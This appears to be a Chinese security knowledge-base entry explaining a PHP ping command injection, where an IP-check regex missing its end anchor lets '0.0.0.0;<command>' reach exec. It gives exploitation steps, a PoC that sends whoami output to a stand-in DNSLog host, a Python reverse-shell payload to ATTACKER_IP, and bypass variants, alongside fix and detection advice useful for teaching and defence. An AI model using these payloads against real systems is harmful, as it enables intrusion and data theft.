---
id: web-php-rce-ping-regex-no-end-anchor-semicolon-dnslog
title: PHP ping 命令注入：IP 校验正则缺少 $ 结尾锚点，0.0.0.0;命令 直接拼进 exec，DNSLog 取回显
type: scenario
domain: web
path: web/php/rce
technique: ping-command-injection-regex-missing-end-anchor-semicolon
tags:
- php
- rce
- command-injection
- regex-bypass
- ping
- dnslog
- reverse-shell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1417
  verified_at: '2026-12-20T10:03:12+08:00'
  notes: 已对照原文与截图核对：机制、前提、步骤与 PoC 一致；无未验证点
url: /docs/web/php/rce/web-php-rce-ping-regex-no-end-anchor-semicolon-dnslog/
draft: false
kb_aliases:
- ping 命令注入
- IP 正则未锚定结尾
- 0.0.0.0; 命令注入
- exec ping 分号注入
- DNSLog 命令回显
- 监控工具 命令注入
---

## 一句话结论

监控类小工具把用户提交的 `ip` 直接拼进 `exec('ping -c 1 '.$ip)`，而校验只有 `preg_match('/^(([1-9]?[0-9]|...).){3}(...)/', $ip)`——正则只有开头 `^`、没有结尾 `$`，只要前缀形似 IPv4 就放行；前端 JS 的 IP 格式检查可被直接 POST 绕过。提交 `ip=0.0.0.0;<命令>` 即在 ping 之后以 `;` 追加任意 shell 命令执行，页面无命令回显时用 DNSLog 外带结果或直接反弹 shell。

## 原理

- **拼接点**：`$ip = $_POST["ip"]; ... exec('ping -c 1 '.$ip, $cmd_result);`，未做 `escapeshellarg()`；`exec` 走 `/bin/sh -c`，`;`、`|`、`&&`、反引号、`$()` 都会产生新的命令。
- **校验缺陷**：`preg_match('/^(([1-9]?[0-9]|1[0-9]{2}|2[0-4][0-9]|25[0-5]).){3}([1-9]?[0-9]|1[0-9]{2}|2[0-4][0-9]|25[0-5])/', $ip)` 只有 `^` 没有 `$`（且最后一段也只是匹配前缀），`preg_match` 找到开头的 IPv4 形状即返回 1；其后的任意字符（`;...`）完全不参与校验。
- **前端 JS 校验无效**：页面里 `chk = ip.match(/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/); if (!chk) alert(...)`，但提交发生在浏览器端，直接 POST 到 `index.php` 即可跳过。
- **为什么需要 DNSLog**：`ping` 输出只被用来 parse `100% packet loss`/`0% packet loss` 判断目标存活，命令的 stdout 不显示在页面上；无回显时用外带（`curl http://<dnslog>/`命令``），DNSLog 平台记录子域/路径中的命令输出；有出网条件直接反弹 shell 更快。
- **命令仍会执行**：`ping -c 1 0.0.0.0` 之后 `;` 分隔的命令独立运行，不受 ping 结果影响；即使 ping 耗时/失败也照常执行。

## 触发条件

- PHP 使用 `exec`/`system`/`shell_exec`/`passthru` 等执行 `ping` 且参数直接拼接、未 `escapeshellarg`。
- 格式校验正则缺少结束锚定 `$`（或只做部分匹配、依赖客户端 JS 校验）。
- 攻击者可直接向 PHP 端点 POST 任意 `ip` 值（前端校验可忽略）。
- 需要 DNSLog/反弹时，目标可发起外联 DNS/HTTP/TCP。

## 利用步骤

1. 查看页面源码（如 `index.txt` 等源码泄露）确认：`exec('ping -c 1 '.$ip)` 的拼接方式、正则是否缺 `$`、前端 JS 校验逻辑。
2. 直接 POST 一个合法 IP + 分号命令：`ip=0.0.0.0;id`，确认请求被处理（页面仍显示 Target is alive/not alive 的常规分支即可）。
3. 无回显验证命令执行：`ip=0.0.0.0;curl http://<你的dnslog子域>/`whoami``；在 DNSLog 平台查看请求记录中带出的命令输出。
4. 需要交互时反弹 shell：先在自己 VPS 上 `nc -lvvp 8888` 监听，再 POST python 一行式（见 PoC），获得 `/bin/sh` 终端。
5. 在 shell 中 `ls`、`cat` 读取目标文件；或在无外联时改用带外写的形式把结果写到 Web 可访问目录再 GET。
6. 结束后清理/关闭监听，按授权范围报告。

## PoC

```http
POST /index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

ip=0.0.0.0%3Bcurl%20http%3A%2F%2Fyour.dnslog.example%2F%60whoami%60
```

```text
# 解码后：ip=0.0.0.0;curl http://your.dnslog.example/`whoami`
```

反弹 shell（先在 VPS 执行 `nc -lvvp 8888`）：

```http
POST /index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

ip=0.0.0.0;python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",8888));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

## 变体与关联

- **分隔符**：`;`、`|`、`||`、`&&`、`&`、换行（`%0a`）、反引号、`$()` 都可以起新命令；空格可用 `${IFS}` 或 Tab 替代。
- **有黑名单/长度限制时**：若 `;` 被拦或只允许很短输入，用 `%0a` 换行起新命令、或拆短命令（[[web-php-rce-ping-ip-regex-no-end-anchor-newline-short-command]]）。
- **同 sink 其他案例**：`php/ping.php` 把 `jsondata[ip]` 直接拼进 `exec`，`; whoami` 注入（[[web-php-rce-icpas-ping-ip-exec-command-injection]]）。
- **无回显外带**：DNSLog（`curl`/`ping`/`nslookup` 带子域）、HTTP 回连、ICMP 外带；可配合 `sleep`/时间盲注确认。
- **反弹 shell**：python、bash `bash -i >& /dev/tcp/...`、`nc -e`、perl 等；注意目标是否有 python/bash。
- **边界**：改用 `escapeshellarg` + `proc_open` 参数数组、`filter_var($ip, FILTER_VALIDATE_IP)`、正则改为 `^...$` 全串匹配后失效；`disable_functions` 禁掉 exec 系列也无法直接利用。

## 检测与防御

- **修复**：不要拼接 shell 命令；用 `filter_var($ip, FILTER_VALIDATE_IP)` 严格校验并用 `escapeshellarg($ip)`；更佳是 `proc_open(['ping','-c','1',$ip], ...)` 参数数组。
- **校验**：正则必须 `^...$` 全串匹配，不能只锚定开头；不要依赖前端 JS 校验。
- **加固**：Web 进程最小权限；出站网络限制（DNS/HTTP/TCP 白名单）；禁用不必要的 `exec` 系列函数（`disable_functions`）。
- **检测**：请求中 `ip` 等参数出现 `;`、`|`、`&`、反引号、`$(`、`%0a`；`ping` 进程出现异常子进程（`sh`、`curl`、`whoami`）；DNS 请求指向非常见域/VPS IP；Web 目录出现异常写入文件。
